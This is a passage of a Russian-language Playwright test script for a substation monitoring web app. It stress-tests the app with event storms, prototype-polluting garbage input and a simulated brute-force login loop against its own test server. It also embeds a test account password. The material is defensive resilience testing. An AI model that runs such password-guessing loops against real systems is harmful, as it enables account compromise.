        ok(s.errs === 0 && pe === 0 && s.bad.length === 0, label + ': ни одной необработанной ошибки, все числа состояния и рядов графиков конечные', 'errs=' + s.errs + ' pageerr=' + pe + ' bad=' + s.bad.join(','));
        ok(d.length === 0 && max < 1500, label + ': на экране нет «NaN / undefined / Infinity / [object Object]», вкладка отвечала (самая долгая задержка ' + max + ' мс)', d.join(' | ') + ' max=' + max);
        return s;
      };
      /* 7.1 ограничитель повторов: автоматические записи — не больше 5 в минуту на узел и вид события; действия людей — все */
      const g0 = await snap();
      for (let i = 0; i < 8; i++) await fire('abai:ats', { auto: true, to: 'IN2' });
      for (let i = 0; i < 8; i++) await fire('abai:ats', { auto: false, to: 'IN2' });
      const g1 = await snap();
      ok(g1.n.ats - g0.n.ats === 5, 'сбойный сигнал: 8 автоматических переключений АВР → в журнале ровно 5 записей, остальные 3 свёрнуты в счётчик', JSON.stringify({ было: g0.n.ats, стало: g1.n.ats }));
      ok(g1.n.manual - g0.n.manual === 8, 'а 8 ручных переключений сотрудника записаны ВСЕ 8: ограничитель не касается действий людей', JSON.stringify({ было: g0.n.manual, стало: g1.n.manual }));
      /* 7.2 чистый поток */
      let w = await watch('clean', 3000), s = await sane('чистый поток 20 Гц', w.max);
      ok(s.source === 'hw' && Math.abs(s.T - 35) < 2, 'источник переключился на оборудование (hw), температура на экране ≈ 35 °C', 'source=' + s.source + ' T=' + s.T);
      /* 7.3 дребезг напряжения */
      const d0 = await snap(); w = await watch('flapU', 6000); await sleep(300);
      s = await sane('дребезг напряжения 0 ↔ 220 кВ на каждом такте (20 Гц, 6 с)', w.max);
      ok(s.n.blackout - d0.n.blackout <= 5 && s.audit - d0.audit <= 14 && s.toasts <= 4, 'журнал не залит: записей «блэкаут» ' + (s.n.blackout - d0.n.blackout) + ' (не больше 5), всего новых ' + (s.audit - d0.audit) + '; живых уведомлений ' + s.toasts + ' (не больше 4)', JSON.stringify({ blackout: s.n.blackout - d0.n.blackout, all: s.audit - d0.audit, toasts: s.toasts }));
      /* 7.4 мигание связи (после него подстанция начинается «с чистого листа»: защёлкнутых аварий нет) */
      const f0 = await snap(); w = await watch('flap', 40); await run('clean', 1500);
      s = await sane('связь с оборудованием «мигает»: 40 раз потеряна и возвращена за ~3 с', w.max);
      ok(s.n.on - f0.n.on <= 5 && s.n.off - f0.n.off <= 5 && s.audit - f0.audit <= 16, 'журнал не залит: «связь есть» ' + (s.n.on - f0.n.on) + ', «связь потеряна» ' + (s.n.off - f0.n.off) + ' (не больше 5 каждого), всего новых ' + (s.audit - f0.audit), JSON.stringify({ on: s.n.on - f0.n.on, off: s.n.off - f0.n.off, all: s.audit - f0.audit }));
      const st1 = await api(P, 'GET', '/state');
      ok(s.source === 'hw' && st1.status === 200, 'после мигания и возврата чистого потока источник — оборудование; сервер жив, токен действует, смену не заблокировал ограничитель запросов', 'source=' + s.source + ' /state=' + st1.status);
      /* 7.5 мусор */
      const a0 = s.audit, a0k = s.keys; w = await watch('garbage', 3000); await run('clean', 1200);
      s = await sane('3000 «мусорных» событий (NaN, строки вместо чисел, объекты, мегабайтные строки, __proto__, лишние типы, недоделанные пакеты)', w.max);
      ok(s.source === 'hw' && Number.isFinite(s.T) && s.T >= -90 && s.T <= 1500 && !s.polluted, 'после мусора поток продолжается: источник hw, температура на экране — число в пределах датчика (' + (+s.T).toFixed(1) + ' °C; фильтры ещё сглаживают «правдоподобный» мусор, полный возврат к датчику проверяет п. 7.9), прототипы страницы не загрязнены', JSON.stringify({ source: s.source, T: s.T, polluted: s.polluted }));
      const hw = await P.evaluate(() => ({ log: document.getElementById('hwLog').textContent.length, dev: document.querySelectorAll('#hwDevices .hw-dev').length, last: sessionStorage.getItem('abai.s.hwlast') }));
      ok(hw.log <= 40 * 175 && hw.dev <= 16 && (hw.last === null || hw.last.length < 400), 'окно «Оборудование» не раздуто: журнал канала ' + hw.log + ' знаков (мегабайтные строки обрезаны), устройств в списке ' + hw.dev + ', мусорная «последняя связь» в sessionStorage не осела', JSON.stringify(hw).slice(0, 200));
      const gk = Object.keys(s.keys).filter(k => (s.keys[k] - (a0k[k] || 0)) > 0).map(k => k + '×' + (s.keys[k] - (a0k[k] || 0))).join(' ');
      ok(s.audit - a0 <= 18, 'мусор не залил журнал аудита: новых записей ' + (s.audit - a0) + ' (каждый вид системного события — не больше 5 в минуту): ' + gk);
      /* 7.6 скачки */
      const j0 = await snap(); w = await watch('jumps', 5000);
      s = await sane('скачки показаний между крайними значениями (T −90 ↔ 1500 °C, I 0 ↔ 100 000 А, U 0 ↔ 1200 кВ, вибрация 0 ↔ 160 g) на 40 Гц', w.max);
      ok(['', 'heat', 'false', 'blackout'].indexOf(s.alarm) >= 0 && s.audit - j0.audit <= 24, 'состояние аварии осмысленно («' + (s.alarm || 'нет') + '»), журнал не залит (' + (s.audit - j0.audit) + ' новых записей)');
      /* 7.7 двадцать тысяч событий подряд */
      w = await watch('storm', 20000); const st = w.r;
      s = await sane('20 000 событий подряд без пауз (60 % — правдоподобный поток, 40 % — мусор)', w.max);
      const maxLen = Math.max.apply(null, Object.keys(s.lens).map(k => s.lens[k]));
      ok(st.ms < 25000 && (st.heap === 0 || st.heap < 150e6) && maxLen <= 5000, 'шторм обработан за ' + st.ms + ' мс, память выросла на ' + Math.round(st.heap / 1e6) + ' МБ, ряды графиков не раздулись (' + maxLen + ' точек)', JSON.stringify({ ms: st.ms, heap: st.heap, lens: s.lens }));
      /* 7.8 пропажа каналов: ток, ветер и вибрация замолчали на 17 с (срок годности канала 15 с) */
      await run('clean', 1500); w = await watch('drop', 17000);
      s = await sane('пропали каналы тока, ветра и вибрации на 17 с', w.max);
      ok(s.have.I === false && s.have.v === false && Number.isFinite(s.I), 'замолчавшие каналы помечены «нет данных» (have.I и have.v = false), старый ток не выдаётся за живой', JSON.stringify({ have: s.have, I: s.I }));
      await run('clean', 1200); s = await snap();
      ok(s.have.I === true && s.have.v === true, 'как только данные вернулись, каналы снова «на связи»');
      /* 7.9 восстановление */
      const r0 = Date.now(); let max9 = 0;                                                                   // резерв EKF, включённый «холодными» скачками, возвращает управление датчику: по замыслу не позже чем через 60 с правдоподобных отсчётов
      do { w = await watch('clean', 5000); max9 = Math.max(max9, w.max); s = await snap(); } while ((Math.abs(s.T - 35) >= 3 || s.ekf) && Date.now() - r0 < 85000);
      const rec = Math.round((Date.now() - r0) / 1000); s = await sane('чистый поток после всех испытаний', max9);
      ok(s.source === 'hw' && Math.abs(s.T - 35) < 3 && !s.ekf, 'температура на экране снова следует за датчиком (≈ 35 °C, сейчас ' + (+s.T).toFixed(1) + '), резерв EKF отпустил управление за ' + rec + ' с чистого потока (предел замысла — 60 с)', JSON.stringify({ source: s.source, T: s.T, ekf: s.ekf }));
      if (s.alarm && !s.acked) { await P.evaluate(() => PINN.ack()); await sleep(400); s = await snap(); }
      ok(!s.alarm || s.acked, 'авария, если она «защёлкнулась» на скачках, квитируется — не залипает');
      /* 7.10 телефон жюри и второй ПК */
      await sleep(1500);
      for (const [n, D, key, phone] of [['телефон жюри (375×812)', jur, 'ju', true], ['второй ПК смены', FW, 'fw', false]]) {
        const d = await dirty(D.page), sw = await D.page.evaluate(() => document.scrollingElement.scrollWidth);
        ok(d.length === 0 && perr(D) === e0[key] && (!phone || sw <= 375), n + ': текст и графики чистые, ошибок страницы нет' + (phone ? ', горизонтальной прокрутки нет (ширина ' + sw + ' ≤ 375)' : ''), d.join(' | ') + ' pageerr=' + (perr(D) - e0[key]) + ' sw=' + sw);
      }
      const live = run('clean', 4500); await sleep(1200); const ts1 = await jur.page.evaluate(() => PINN.state().ts); await sleep(2200); const ts2 = await jur.page.evaluate(() => PINN.state().ts); await live;
      ok(ts2 > ts1, 'телефон жюри продолжает получать живые такты подстанции после всего, пока идёт поток (метка времени растёт: +' + (ts2 - ts1) + ' мс)');
      /* 7.11 сводные записи и очередь записей */
      const storm = await waitFor(P, () => Store.audit.list().some(e => e.k === 'ev.storm'), null, 75000);
      const sm = await P.evaluate(() => Store.audit.list().filter(e => e.k === 'ev.storm').map(e => ({ n: e.p && e.p.n, node: e.node, text: I18N.t('ev.storm', e.p) })));
      ok(storm && sm.length >= 1 && sm.every(x => x.n >= 1 && !BAD_TEXT.test(x.text)), 'свёрнутые повторы объявлены сводными записями («' + (sm[0] && sm[0].text) + '»): ' + sm.length + ' шт., по одной на узел и вид события', JSON.stringify(sm).slice(0, 300));
      ok(await waitFor(P, () => Store.audit.list().filter(e => e.pending).length === 0, null, 20000), 'все записи, сделанные во время шторма (в том числе сводные), подтверждены сервером — очередь записей не застряла');
      const fin = await api(P, 'GET', '/state');
      ok(fin.status === 200 && fin.json.audit.items.some(e => e.k === 'ev.storm'), 'сводная запись есть и на сервере — её видят все устройства', 'status=' + fin.status);
      await P.evaluate(() => { try { sessionStorage.removeItem('abai.s.hwlast'); } catch (e) { /* ok */ } const m = document.getElementById('mHardware'), c = m && m.querySelector('[data-close]'); if (c) c.click(); });
    });

    /* ---------------------------------------------------------------- 8 */
    await section(8, 'Перебор пароля через экран входа: одинаковые ответы, блокировка с отсчётом, устойчивость к F5, пароль нигде не остаётся', async () => {
      const bf = await device(browser); allLogs.push(bf.logs); X.bf = bf;
      const P = bf.page; await P.goto(srv.url + '/index.html'); await P.waitForSelector('#loginUser'); await sleep(900);
      const read = () => P.evaluate(() => { const m = document.getElementById('authMsg'); return { msg: m.hidden ? '' : m.textContent, lock: m.dataset.lock === '1', locked: document.body.classList.contains('locked'), tok: sessionStorage.getItem('abai.s.tok'), pass: document.getElementById('loginPass').value }; });
      const attempt = async (u, p) => { await P.fill('#loginUser', u); await P.fill('#loginPass', p); await P.press('#loginPass', 'Enter'); await sleep(500); return read(); };
      const secs = t => +(String(t).match(/\d+/) || [0])[0];
      /* 8.1 существующий и несуществующий логин: один и тот же нейтральный ответ */
      const a = await attempt('disp.smena', 'wrong-pass-1'), b = await attempt('nobody.zzz', 'wrong-pass-1');
      ok(a.msg !== '' && a.msg === b.msg && !a.lock && !b.lock && a.locked && b.locked && !a.tok && !b.tok && a.pass === '' && b.pass === '', 'неверный пароль и несуществующий логин получают одинаковый нейтральный ответ («' + a.msg + '»); пароль из поля стёрт, токена нет', JSON.stringify({ a: a.msg, b: b.msg }));
      /* 8.2 блокировка настоящего и выдуманного логина наступает на одной и той же попытке и выглядит одинаково (два чистых устройства — у каждого свой счёт ошибок) */
      const until = async user => {
        const D = await device(browser); allLogs.push(D.logs); X['bf_' + user] = D; await D.page.goto(srv.url + '/index.html'); await D.page.waitForSelector('#loginUser'); await sleep(700);
        let n = 0, r = null;
        do { n++; await D.page.fill('#loginUser', user); await D.page.fill('#loginPass', 'wrong-' + n);
          const reply = D.page.waitForResponse(x => /\/auth\/login/.test(x.url()) && x.request().method() === 'POST', { timeout: 6000 }).catch(() => null);   // каждая попытка дожидается ответа сервера: при нагрузке следующий Enter не уходит, пока предыдущий запрос в пути
          await D.page.press('#loginPass', 'Enter'); await reply; await sleep(250); r = await D.page.evaluate(() => ({ lock: document.getElementById('authMsg').dataset.lock === '1', msg: document.getElementById('authMsg').textContent })); } while (!r.lock && n < 9);
        return { n, lock: r.lock, msg: r.msg };
      };
      const e1 = await until('disp.smena'), e2 = await until('nobody.zzz'), norm = m => m.replace(/\d+/, 'N');
      ok(e1.lock && e2.lock && e1.n === e2.n && e1.n <= 6 && norm(e1.msg) === norm(e2.msg), 'на чистом устройстве блокировка наступает на одной и той же попытке для настоящего и выдуманного логина (' + e1.n + ' и ' + e2.n + '), текст одинаковый — по ответу сервера логины не перебрать', JSON.stringify({ e1, e2 }));
      let n1 = 0, r1 = a;
      while (!r1.lock && n1 < 9) { n1++; r1 = await attempt('disp.smena', 'wrong-pass-' + (n1 + 1)); }
      ok(r1.lock, 'и на первом устройстве подбор пароля упирается в блокировку (после ' + (n1 + 1) + '-й ошибки подряд)', JSON.stringify(r1));
      /* 8.3 живой отсчёт; правильный пароль во время блокировки не пускает */
      const t1 = secs(r1.msg); await sleep(1300); const t2 = secs((await read()).msg);
      ok(t1 > 0 && t1 <= 30 && t2 < t1, 'на экране живой отсчёт блокировки: ' + t1 + ' → ' + t2 + ' с', 'msg=' + r1.msg);
      const c = await attempt('disp.smena', 'operator123');
      ok(c.lock && c.locked && !c.tok, 'правильный пароль во время блокировки НЕ пускает: токена нет, экран входа на месте, отсчёт продолжается', JSON.stringify(c));
      /* 8.4 F5 блокировку не снимает: её держит сервер */
      await P.reload(); await P.waitForSelector('#loginUser'); await sleep(900);
      const d = await attempt('disp.smena', 'operator123');
      ok(d.lock && d.locked && !d.tok, 'после перезагрузки страницы блокировка сохраняется (её держит сервер, а не вкладка)', JSON.stringify(d));
      /* 8.5 пароль нигде не остался; cookie нет вовсе */
      const tr = await P.evaluate(() => { const all = []; [localStorage, sessionStorage].forEach(st => { for (let i = 0; i < st.length; i++) { const k = st.key(i); all.push(k + '=' + st.getItem(k)); } }); return { hit: all.filter(x => /wrong-pass|operator123/.test(x)).length, url: location.href, cookie: document.cookie }; });
      ok(tr.hit === 0 && !/wrong-pass|operator123/.test(tr.url) && tr.cookie === '', 'ни введённые, ни правильный пароль не оседают в хранилищах и адресной строке; cookie у приложения нет вовсе', JSON.stringify(tr));
      /* 8.6 блокировка временная: когда отсчёт закончился, правильный пароль пускает */
      const rest = secs((await read()).msg); await sleep((rest + 1.5) * 1000);
      await P.fill('#loginUser', 'disp.smena'); await P.fill('#loginPass', 'operator123'); await P.press('#loginPass', 'Enter');
      ok(await waitFor(P, () => !document.body.classList.contains('locked') && !!Store.session.user, null, 12000), 'когда отсчёт закончился (ждали ' + rest + ' с), правильный пароль пускает — блокировка временная, не вечная');
    });

    /* @@NEXT@@ */
  } finally {
    for (const k of Object.keys(X)) { try { await X[k].ctx.close(); } catch (e) { /* ok */ } }
    await browser.close(); if (srv) srv.stop();
  }

  /* ---------------------------------------------------------------- итог */
  const flat = allLogs.concat(extra).reduce((a, l) => a.concat(l), []).filter(l => !/favicon/.test(l)), errs = flat.filter(l => !EXPECTED.test(l));
  if (want(99) || !ONLY.length) { console.log('\n[99] Консоль: 0 ошибок и предупреждений (кроме ожидаемых отказов API 4xx на нарочно враждебные запросы)'); ok(errs.length === 0, 'консоль чиста за все блоки', errs.slice(0, 6).join(' | ')); }
  console.log('\n==== ИТОГ (этап 6, краш-тесты в браузере): ' + pass + ' ✓ / ' + fail + ' ✗ ===='); if (fail) { console.log(fails.map(f => ' ✗ ' + f).join('\n')); process.exit(1); }
})();
